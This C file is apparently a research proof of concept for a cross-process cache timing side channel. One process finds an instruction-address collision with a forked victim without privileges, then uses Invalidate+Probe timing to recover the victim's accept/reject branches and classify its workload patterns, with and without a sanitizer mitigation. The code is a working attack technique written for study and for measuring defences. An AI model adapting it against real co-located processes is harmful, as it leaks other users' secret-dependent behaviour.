/*
 * Experiment 7: Proof-of-Concept Control-Flow Distribution & Workload-Trace
 *               Classification Benchmark (with Sanitizer Ablation)
 *
 * Uses two separate OS processes (Process A and Process B via fork()) on the
 * same physical core with disjoint private memory and blind unprivileged
 * PageSweep (no /proc/self/pagemap or root required):
 *
 *   Part A — Proof-of-Concept Rejection-Loop Distribution:
 *     Models a 400-iteration rejection-sampling loop (25% ACCEPT / 75% REJECT)
 *     in Process B. Process A records per-iteration Invalidate+Probe latencies
 *     under both unmitigated (k=0) and sanitized (k=3) boundaries.
 *
 *   Part B — Proof-of-Concept 6-Class Workload-Trace Classification:
 *     Process B executes 6 distinct temporal execution patterns
 *     (Workload_A .. Workload_F, 24 time slots each, 20 traces per class).
 *     Process A records 24-dimensional latency traces under both unmitigated
 *     (k=0) and sanitized (k=3) boundaries for cross-validated classification.
 */

#include "../include/zenfetch.h"
#include <getopt.h>
#include <stdatomic.h>
#include <sys/wait.h>

enum {
    CMD_SKIP_LOAD  = 0,
    CMD_EXEC_LOAD  = 1,
    CMD_RELOCATE_B = 2
};

typedef struct {
    atomic_int turn;
    atomic_int stop;
    uint8_t cmd;
    size_t b_load_off;
} ipc_ctrl_t;

static void warm_and_flush_slice(uint8_t *p) {
    for (int i = 0; i < 16; i++) {
        (void)*(volatile uint8_t *)(p + (size_t)i * ZF_PAGE_SIZE + 2048);
        zf_clflush(p + (size_t)i * ZF_PAGE_SIZE);
    }
    zf_barrier();
    zf_delay_cycles(4000);
}

static void fill_half_and_evictors(uint8_t *page, int half, int phase, size_t *out_ev_base) {
    memset(page, 0x90, ZF_PAGE_SIZE);
    size_t start = (half == 0) ? 0 : 0x800;
    size_t end   = (half == 0) ? 0x800 : (ZF_PAGE_SIZE - 3);
    size_t ev_base = (half == 0) ? 0xa00 : 0x200;

    for (size_t off = start + (size_t)phase; off < end; off += 4) {
        if (off + 4 <= ZF_PAGE_SIZE) {
            memcpy(page + off, ZF_LOAD_RET_GADGET, 4);
        }
    }
    for (int j = 0; j < 8; j++) {
        size_t low5 = (size_t)(phase + j * 4);
        for (int w = 0; w < 4; w++) {
            size_t eoff = ev_base + (size_t)w * 0x40 + low5;
            memcpy(page + eoff, ZF_LOAD_RET_GADGET, 4);
        }
    }
    __builtin___clear_cache((char *)page, (char *)(page + ZF_PAGE_SIZE));
    zf_cpuid_serialize();
    *out_ev_base = ev_base;
}

static void run_child_process(int core, ipc_ctrl_t *ctrl,
                              uint8_t *b_code, size_t init_load_off) {
    if (zf_pin_core(core) != 0) _exit(1);

    memset(b_code, 0x90, ZF_PAGE_SIZE);
    zf_load_fn_t b_load = zf_place_gadget(b_code, init_load_off);

    uint8_t *b_data = (uint8_t *)mmap(NULL, 8 * ZF_PAGE_SIZE, PROT_READ | PROT_WRITE,
                                      MAP_PRIVATE | MAP_ANONYMOUS | MAP_POPULATE, -1, 0);
    if (b_data == MAP_FAILED) _exit(2);
    memset(b_data, 0x33, 8 * ZF_PAGE_SIZE);
    for (int i = 0; i < 8; i++) {
        (void)*(volatile uint8_t *)(b_data + (size_t)i * ZF_PAGE_SIZE + 2048);
    }
    zf_barrier();

    uint8_t *target_line = b_data + 2 * ZF_PAGE_SIZE;

    atomic_store_explicit(&ctrl->turn, 0, memory_order_release);
    sched_yield();

    while (1) {
        while (atomic_load_explicit(&ctrl->turn, memory_order_acquire) != 1) {
            if (atomic_load_explicit(&ctrl->stop, memory_order_acquire)) goto done;
            sched_yield();
        }
        if (atomic_load_explicit(&ctrl->stop, memory_order_acquire)) goto done;

        uint8_t cmd = ctrl->cmd;
        if (cmd == CMD_RELOCATE_B) {
            memset(b_code, 0x90, ZF_PAGE_SIZE);
            b_load = zf_place_gadget(b_code, ctrl->b_load_off);
        } else {
            zf_clflush(target_line);
            zf_barrier();
            zf_delay_cycles(3000);
            if (cmd == CMD_EXEC_LOAD) {
                zf_lfence(); /* Prevent branch misprediction from transiently invoking b_load on CMD_SKIP_LOAD */
                b_load(target_line);
                zf_mfence();
            }
        }

        zf_barrier();
        atomic_store_explicit(&ctrl->turn, 0, memory_order_release);
        sched_yield();
    }

done:
    munmap(b_data, 8 * ZF_PAGE_SIZE);
    _exit(0);
}

static uint64_t probe_once(zf_load_fn_t a_load, zf_load_fn_t ev_fns[4],
                           uint8_t *ev_data, zf_load_fn_t san_fns[4],
                           uint8_t *san_data, uint8_t *buf, size_t *cursor,
                           ipc_ctrl_t *ctrl, uint8_t cmd, int san_k) {
    const int stride = 3;
    size_t sidx = ((*cursor)++) & 1U;
    uint8_t *p = buf + sidx * 16 * ZF_PAGE_SIZE;

    warm_and_flush_slice(p);
    for (int k = 0; k < 4; k++) {
        zf_clflush(ev_data + (size_t)k * 2 * ZF_PAGE_SIZE);
    }
    if (san_k > 0 && san_data) {
        for (int k = 0; k < san_k; k++) {
            zf_clflush(san_data + (size_t)k * 2 * ZF_PAGE_SIZE);
        }
    }
    zf_barrier();
    zf_delay_cycles(3000);

    for (int k = 0; k < 4; k++) {
        ev_fns[k](ev_data + (size_t)k * 2 * ZF_PAGE_SIZE);
        zf_mfence();
    }
    zf_barrier();
    zf_delay_cycles(1500);

    for (volatile int i = 0; i < 3; i++) {
        zf_call_gadget_nospec(a_load, p + (size_t)(i * stride) * ZF_PAGE_SIZE);
        zf_mfence();
    }
    zf_barrier();

    ctrl->cmd = cmd;
    atomic_store_explicit(&ctrl->turn, 1, memory_order_release);
    while (atomic_load_explicit(&ctrl->turn, memory_order_acquire) != 0) {
        sched_yield();
    }

    if (san_k > 0 && san_fns && san_data) {
        zf_barrier();
        for (int k = 0; k < san_k; k++) {
            san_fns[k](san_data + (size_t)k * 2 * ZF_PAGE_SIZE);
            zf_mfence();
        }
        zf_lfence();
    }

    zf_barrier();
    zf_call_gadget_nospec(a_load, p + (size_t)(3 * stride) * ZF_PAGE_SIZE);
    zf_barrier();
    zf_delay_cycles(8000);

    return zf_time_load(p + (size_t)(4 * stride) * ZF_PAGE_SIZE);
}

static void prescreen_quiet_sets(uint8_t *a_code, uint8_t *ev_data, uint8_t *san_data,
                                 uint8_t *buf, size_t *cursor, ipc_ctrl_t *ctrl,
                                 uint64_t threshold, uint8_t quiet[32]) {
    for (int s = 0; s < 32; s++) {
        memset(a_code, 0x90, ZF_PAGE_SIZE);
        zf_load_fn_t fa = zf_place_gadget(a_code, 0x100 + (size_t)s);
        zf_load_fn_t ev[4], san[4];
        for (int w = 0; w < 4; w++) {
            ev[w]  = zf_place_gadget(a_code, 0xa00 + (size_t)w * 0x40 + (size_t)s);
            san[w] = zf_place_gadget(a_code, 0xc00 + (size_t)w * 0x40 + (size_t)s);
        }
        int hits = 0;
        for (int r = 0; r < 6; r++) {
            if (probe_once(fa, ev, ev_data, san, san_data, buf, cursor, ctrl, CMD_SKIP_LOAD, 2) < threshold) {
                hits++;
            }
        }
        quiet[s] = (hits >= 5) ? 1 : 0;
    }
}

static int find_colliding_offset_blind(uint8_t *a_code, uint8_t *ev_data,
                                       uint8_t *buf, size_t *cursor,
                                       ipc_ctrl_t *ctrl, uint64_t threshold,
                                       const uint8_t quiet[32]) {
    for (int half = 0; half < 2; half++) {
        size_t start = (half == 0) ? 0 : 0x800;
        size_t end   = (half == 0) ? 0x800 : (ZF_PAGE_SIZE - 3);
        for (int phase = 0; phase < 4; phase++) {
            size_t ev_base = 0;
            fill_half_and_evictors(a_code, half, phase, &ev_base);

            for (size_t off = start + (size_t)phase; off < end; off += 4) {
                size_t low5 = off & 0x1fU;
                if (!quiet[low5]) continue;

                zf_load_fn_t cand = (zf_load_fn_t)(a_code + off);
                zf_load_fn_t ev_fns[4];
                for (int w = 0; w < 4; w++) {
                    ev_fns[w] = (zf_load_fn_t)(a_code + ev_base + (size_t)w * 0x40 + low5);
                }

                int misses = 0;
                for (int r = 0; r < 2; r++) {
                    if (probe_once(cand, ev_fns, ev_data, NULL, NULL, buf, cursor, ctrl, CMD_EXEC_LOAD, 0) >= threshold) {
                        misses++;
                    }
                }
                if (misses == 2) {
                    int skip_hits = 0, exec_misses = 0;
                    for (int r = 0; r < 8; r++) {
                        uint8_t c1 = (r & 1) ? CMD_EXEC_LOAD : CMD_SKIP_LOAD;
                        uint8_t c2 = (r & 1) ? CMD_SKIP_LOAD : CMD_EXEC_LOAD;
                        uint64_t d1 = probe_once(cand, ev_fns, ev_data, NULL, NULL, buf, cursor, ctrl, c1, 0);
                        uint64_t d2 = probe_once(cand, ev_fns, ev_data, NULL, NULL, buf, cursor, ctrl, c2, 0);
                        if (c1 == CMD_SKIP_LOAD) {
                            if (d1 < threshold) skip_hits++;
                            if (d2 >= threshold) exec_misses++;
                        } else {
                            if (d2 < threshold) skip_hits++;
                            if (d1 >= threshold) exec_misses++;
                        }
                    }
                    if (skip_hits >= 7 && exec_misses >= 7) {
                        return (int)off;
                    }
                }
            }
        }
    }
    return -1;
}

/* 6 distinct 24-slot workload signatures (0 = idle/other path, 1 = active path) */
static const uint8_t WORKLOAD_PATTERNS[6][24] = {
    /* W0: Periodic high-freq burst (every 2 steps) */
    {1,0,1,0,1,0,1,0,1,0,1,0,1,0,1,0,1,0,1,0,1,0,1,0},
    /* W1: Early heavy block (front-loaded) */
    {1,1,1,1,1,1,1,1,1,1,1,1,0,0,0,0,0,0,0,0,0,0,0,0},
    /* W2: Late heavy block (back-loaded) */
    {0,0,0,0,0,0,0,0,0,0,0,0,1,1,1,1,1,1,1,1,1,1,1,1},
    /* W3: Twin bursts (start + end) */
    {1,1,1,1,1,1,0,0,0,0,0,0,0,0,0,0,0,0,1,1,1,1,1,1},
    /* W4: Center plateau */
    {0,0,0,0,0,0,1,1,1,1,1,1,1,1,1,1,1,1,0,0,0,0,0,0},
    /* W5: 3-pulse sparse cadence */
    {1,1,0,0,0,0,0,0,1,1,0,0,0,0,0,0,1,1,0,0,0,0,0,0}
};

int main(int argc, char **argv) {
    int core = 8;
    int rej_iters = 400;
    int fp_traces_per_class = 20;
    const char *rej_csv = NULL;
    const char *fp_csv = NULL;
    int opt;

    while ((opt = getopt(argc, argv, "c:r:t:a:b:h")) != -1) {
        switch (opt) {
        case 'c': core = atoi(optarg); break;
        case 'r': rej_iters = atoi(optarg); break;
        case 't': fp_traces_per_class = atoi(optarg); break;
        case 'a': rej_csv = optarg; break;
        case 'b': fp_csv = optarg; break;
        default:
            fprintf(stderr, "Usage: %s -c <core> [-r rej_iters] [-t traces_per_class] [-a rej.csv] [-b fp.csv]\n", argv[0]);
            return 0;
        }
    }

    if (zf_pin_core(core) != 0) return 1;

    uint8_t *a_code = (uint8_t *)mmap(NULL, ZF_PAGE_SIZE, PROT_READ | PROT_WRITE | PROT_EXEC,
                                      MAP_PRIVATE | MAP_ANONYMOUS | MAP_POPULATE, -1, 0);
    uint8_t *b_code = (uint8_t *)mmap(NULL, ZF_PAGE_SIZE, PROT_READ | PROT_WRITE | PROT_EXEC,
                                      MAP_PRIVATE | MAP_ANONYMOUS | MAP_POPULATE, -1, 0);
    uint8_t *a_buf  = (uint8_t *)mmap(NULL, 32 * ZF_PAGE_SIZE, PROT_READ | PROT_WRITE,
                                      MAP_PRIVATE | MAP_ANONYMOUS | MAP_POPULATE, -1, 0);
    uint8_t *ev_data  = (uint8_t *)mmap(NULL, 16 * ZF_PAGE_SIZE, PROT_READ | PROT_WRITE,
                                        MAP_PRIVATE | MAP_ANONYMOUS | MAP_POPULATE, -1, 0);
    uint8_t *san_data = (uint8_t *)mmap(NULL, 16 * ZF_PAGE_SIZE, PROT_READ | PROT_WRITE,
                                        MAP_PRIVATE | MAP_ANONYMOUS | MAP_POPULATE, -1, 0);
    ipc_ctrl_t *ctrl  = (ipc_ctrl_t *)mmap(NULL, ZF_PAGE_SIZE, PROT_READ | PROT_WRITE,
                                           MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (a_code == MAP_FAILED || b_code == MAP_FAILED || a_buf == MAP_FAILED ||
        ev_data == MAP_FAILED || san_data == MAP_FAILED || ctrl == MAP_FAILED) {
        perror("mmap");
        return 1;
    }
    memset(a_code, 0x90, ZF_PAGE_SIZE);
    memset(b_code, 0x90, ZF_PAGE_SIZE);
    memset(a_buf, 0x42, 32 * ZF_PAGE_SIZE);
    memset(ev_data, 0x5a, 16 * ZF_PAGE_SIZE);
    memset(san_data, 0x6b, 16 * ZF_PAGE_SIZE);
    atomic_init(&ctrl->turn, 1);
    atomic_init(&ctrl->stop, 0);

    zf_cal_t cal = zf_calibrate_threshold(a_buf);
    printf("CALIBRATION,core=%d,l1_hit=%lu,dram_miss=%lu,threshold=%lu\n",
           core, (unsigned long)cal.l1_hit_med,
           (unsigned long)cal.dram_miss_med, (unsigned long)cal.threshold);

    pid_t pid = fork();
    if (pid < 0) { perror("fork"); return 1; }
    if (pid == 0) run_child_process(core, ctrl, b_code, 0x100);

    while (atomic_load_explicit(&ctrl->turn, memory_order_acquire) != 0) sched_yield();

    memset(a_code, 0x90, ZF_PAGE_SIZE);
    memset(a_buf, 0x42, 32 * ZF_PAGE_SIZE);
    memset(ev_data, 0x5a, 16 * ZF_PAGE_SIZE);
    memset(san_data, 0x6b, 16 * ZF_PAGE_SIZE);
    for (int k = 0; k < 4; k++) {
        (void)*(volatile uint8_t *)(ev_data + (size_t)k * 2 * ZF_PAGE_SIZE + 2048);
        (void)*(volatile uint8_t *)(san_data + (size_t)k * 2 * ZF_PAGE_SIZE + 2048);
    }
    for (int w = 0; w < 200; w++) {
        ctrl->cmd = CMD_SKIP_LOAD;
        atomic_store_explicit(&ctrl->turn, 1, memory_order_release);
        while (atomic_load_explicit(&ctrl->turn, memory_order_acquire) != 0) sched_yield();
    }

    size_t cursor = 0;
    uint8_t quiet[32];
    int n_quiet = 0;
    for (int pass = 0; pass < 2 && n_quiet == 0; pass++) {
        prescreen_quiet_sets(a_code, ev_data, san_data, a_buf, &cursor, ctrl, cal.threshold, quiet);
        for (int s = 0; s < 32; s++) n_quiet += quiet[s];
    }
    if (n_quiet == 0) memset(quiet, 1, sizeof(quiet));

    int coll_off = -1;
    for (int attempt = 0; attempt < 32 && coll_off < 0; attempt++) {
        if (attempt > 0) {
            ctrl->cmd = CMD_RELOCATE_B;
            ctrl->b_load_off = 0x100 + (size_t)attempt * 3;
            atomic_store_explicit(&ctrl->turn, 1, memory_order_release);
            while (atomic_load_explicit(&ctrl->turn, memory_order_acquire) != 0) sched_yield();
        }
        coll_off = find_colliding_offset_blind(a_code, ev_data, a_buf, &cursor, ctrl, cal.threshold, quiet);
    }

    if (coll_off < 0) {
        fprintf(stderr, "ERROR: Blind PageSweep failed to locate colliding offset.\n");
        atomic_store_explicit(&ctrl->stop, 1, memory_order_release);
        atomic_store_explicit(&ctrl->turn, 1, memory_order_release);
        waitpid(pid, NULL, 0);
        return 1;
    }

    memset(a_code, 0x90, ZF_PAGE_SIZE);
    zf_load_fn_t a_load = zf_place_gadget(a_code, (size_t)coll_off);
    zf_load_fn_t ev_fns[4], san_fns[4];
    size_t ev_base  = (coll_off < 0x800) ? 0xa00 : 0x200;
    size_t san_base = (coll_off < 0x800) ? 0xc00 : 0x400;
    size_t low5 = (size_t)coll_off & 0x1fU;
    for (int w = 0; w < 4; w++) {
        ev_fns[w]  = zf_place_gadget(a_code, ev_base  + (size_t)w * 0x40 + low5);
        san_fns[w] = zf_place_gadget(a_code, san_base + (size_t)w * 0x40 + low5);
    }
    printf("BLIND_COLLISION,found_off=0x%03x\n", (unsigned)coll_off);

    /* Part A: Proof-of-Concept Rejection-Loop Distribution (25% ACCEPT, 75% REJECT)
     * Run under k=0 (unmitigated) and k=3 (sanitized). */
    FILE *rfp = rej_csv ? fopen(rej_csv, "w") : NULL;
    if (rfp) fprintf(rfp, "san_k,iter,is_accept,probe_cycles\n");

    /* Re-warm after printf/fopen syscalls so iter 0 starts in steady state */
    for (int w = 0; w < 4; w++) {
        (void)probe_once(a_load, ev_fns, ev_data, san_fns, san_data,
                         a_buf, &cursor, ctrl, CMD_SKIP_LOAD, 0);
    }

    const int san_modes[2] = {0, 3};
    for (int sm = 0; sm < 2; sm++) {
        int sk = san_modes[sm];
        uint32_t rng = 0x51a7b3c9U ^ (uint32_t)(sk * 131);
        int tp = 0, fp = 0, tn = 0, fn = 0;
        for (int it = 0; it < rej_iters; it++) {
            rng = rng * 1664525U + 1013904223U;
            int is_accept = (((rng >> 24) & 3U) == 0U) ? 1 : 0; /* 25% accept, 75% reject */
            uint8_t cmd = is_accept ? CMD_EXEC_LOAD : CMD_SKIP_LOAD;
            uint64_t dt = probe_once(a_load, ev_fns, ev_data, san_fns, san_data,
                                     a_buf, &cursor, ctrl, cmd, sk);
            int pred_accept = (dt >= cal.threshold) ? 1 : 0;
            if (is_accept && pred_accept) tp++;
            else if (!is_accept && pred_accept) fp++;
            else if (!is_accept && !pred_accept) tn++;
            else fn++;
            if (rfp) fprintf(rfp, "%d,%d,%d,%lu\n", sk, it, is_accept, (unsigned long)dt);
        }
        double prec = (tp + fp) ? (100.0 * tp / (tp + fp)) : 0.0;
        double rec  = (tp + fn) ? (100.0 * tp / (tp + fn)) : 0.0;
        double acc  = 100.0 * (tp + tn) / rej_iters;
        printf("REJECTION_LOOP,san_k=%d,iters=%d,tp=%d,fp=%d,tn=%d,fn=%d,precision=%.2f,recall=%.2f,accuracy=%.2f\n",
               sk, rej_iters, tp, fp, tn, fn, prec, rec, acc);
        fflush(stdout);
    }
    if (rfp) fclose(rfp);

    /* Part B: Proof-of-Concept 6-Class Workload-Trace Collection (24 slots/trace) */
    FILE *ffp = fp_csv ? fopen(fp_csv, "w") : NULL;
    if (ffp) {
        fprintf(ffp, "san_k,class_id,trace_id");
        for (int s = 0; s < 24; s++) fprintf(ffp, ",t%02d", s);
        fprintf(ffp, "\n");
    }

    for (int sm = 0; sm < 2; sm++) {
        int sk = san_modes[sm];
        for (int cls = 0; cls < 6; cls++) {
            for (int tr = 0; tr < fp_traces_per_class; tr++) {
                if (ffp) fprintf(ffp, "%d,%d,%d", sk, cls, tr);
                for (int slot = 0; slot < 24; slot++) {
                    uint8_t cmd = WORKLOAD_PATTERNS[cls][slot] ? CMD_EXEC_LOAD : CMD_SKIP_LOAD;
                    uint64_t dt = probe_once(a_load, ev_fns, ev_data, san_fns, san_data,
                                             a_buf, &cursor, ctrl, cmd, sk);
                    if (ffp) fprintf(ffp, ",%lu", (unsigned long)dt);
                }
                if (ffp) fprintf(ffp, "\n");
            }
        }
        printf("TRACE_COLLECTION,san_k=%d,classes=6,traces_per_class=%d,slots=24\n",
               sk, fp_traces_per_class);
        fflush(stdout);
    }
    if (ffp) fclose(ffp);

    atomic_store_explicit(&ctrl->stop, 1, memory_order_release);
    atomic_store_explicit(&ctrl->turn, 1, memory_order_release);
    waitpid(pid, NULL, 0);

    munmap(ctrl, ZF_PAGE_SIZE);
    munmap(san_data, 16 * ZF_PAGE_SIZE);
    munmap(ev_data, 16 * ZF_PAGE_SIZE);
    munmap(a_buf, 32 * ZF_PAGE_SIZE);
    munmap(b_code, ZF_PAGE_SIZE);
    munmap(a_code, ZF_PAGE_SIZE);
    return 0;
}
